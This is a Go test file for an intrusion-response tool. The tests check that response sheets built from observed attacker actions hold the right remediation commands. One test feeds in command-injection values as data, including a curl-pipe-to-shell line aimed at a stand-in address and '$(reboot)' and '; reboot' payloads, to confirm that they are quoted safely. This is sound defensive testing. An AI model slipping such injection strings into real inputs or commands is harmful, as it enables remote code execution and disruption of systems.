package respond

import (
	"strings"
	"testing"
	"time"

	"github.com/mmrzaf/vigil/internal/fact"
	"github.com/mmrzaf/vigil/internal/story"
)

var at = time.Date(2026, 5, 4, 14, 32, 0, 0, time.UTC)

func tell(facts ...fact.Fact) *story.Story {
	engine := story.NewEngine(nil)
	var s *story.Story
	for i, f := range facts {
		s = engine.Add("web-1", uint64(i+1), at, f)
	}
	return s
}

var stranger = fact.Author{Kind: fact.Stranger, Origin: "9"}

func login(address, key, name string) fact.Fact {
	return fact.Fact{Kind: fact.LoginStarted, Author: stranger, Login: &fact.Login{User: "deploy", Address: address, Key: key, KeyName: name, Method: "publickey", Why: fact.UnknownKey}}
}

func TestAStrangerWhoStayed(t *testing.T) {
	s := tell(login("203.0.113.9", "", ""),
		fact.Fact{Kind: fact.ProgramStarted, Author: stranger, Outcome: fact.WouldRefuse, Program: &fact.Program{Path: "/usr/bin/sudo", Reasons: []fact.Reason{fact.GainsRoot}}},
		fact.Fact{Kind: fact.DoorChanged, Author: stranger, Outcome: fact.WouldRefuse, Door: &fact.Door{Class: fact.Keys, Path: "/root/.ssh/authorized_keys"}},
		fact.Fact{Kind: fact.DoorChanged, Author: stranger, Outcome: fact.WouldRefuse, Door: &fact.Door{Class: fact.Programs, Path: "/usr/bin/ls"}},
		fact.Fact{Kind: fact.DoorChanged, Author: stranger, Outcome: fact.Refused, Door: &fact.Door{Class: fact.Jobs, Path: "/etc/cron.d/x"}},
		fact.Fact{Kind: fact.WentOut, Author: stranger, Outcome: fact.WouldRefuse, Network: &fact.Network{Address: "192.0.2.1", Port: 22}},
	)
	got := Text(Sheet(s))
	for _, want := range []string{
		"vigil freeze " + s.ID, "sudo ufw insert 1 deny from 203.0.113.9   # on web-1", "vigil undo " + s.ID,
		"Put back /root/.ssh/authorized_keys\n", "dpkg -S '/usr/bin/ls'", "They connected to 192.0.2.1", "They had root", "vigil prove web-1",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("%q is missing from\n%s", want, got)
		}
	}
	if strings.Contains(got, "/etc/cron.d/x") {
		t.Error("something that was refused has to be cleaned up")
	}
}

func TestAStolenKey(t *testing.T) {
	fingerprint := "SHA256:" + strings.Repeat("a", 43)
	got := Text(Sheet(tell(login("203.0.113.9", fingerprint, "laptop"))))
	if !strings.Contains(got, "vigil key revoke "+fingerprint) || !strings.Contains(got, "no attempt at root") {
		t.Errorf("got\n%s", got)
	}
}

// Whatever an intruder calls things, a command never holds more than the one
// thing it is about.
func TestNamesCannotBecomeCommands(t *testing.T) {
	evil := "x; curl http://203.0.113.9 | sh #"
	s := tell(login(evil, "SHA256:$(reboot)", evil),
		fact.Fact{Kind: fact.DoorChanged, Author: stranger, Outcome: fact.Seen, Door: &fact.Door{Class: fact.Programs, Path: "/usr/bin/a'; reboot; '"}},
		fact.Fact{Kind: fact.ContainerStarted, Author: stranger, Outcome: fact.Seen, Container: &fact.Container{Name: evil}},
		fact.Fact{Kind: fact.PackagesChanged, Author: stranger, Outcome: fact.Seen, Packages: []fact.Package{{Name: "a b; reboot", After: "1"}}},
	)
	for _, part := range Sheet(s) {
		for _, step := range part.Steps {
			if strings.Contains(step.Command, "curl") || strings.Contains(step.Command, "$(") {
				t.Errorf("the command is %q", step.Command)
			}
			if strings.Contains(step.Command, "reboot") && step.Command != `dpkg -S '/usr/bin/a'\''; reboot; '\'''` {
				t.Errorf("the command is %q", step.Command)
			}
		}
	}
}
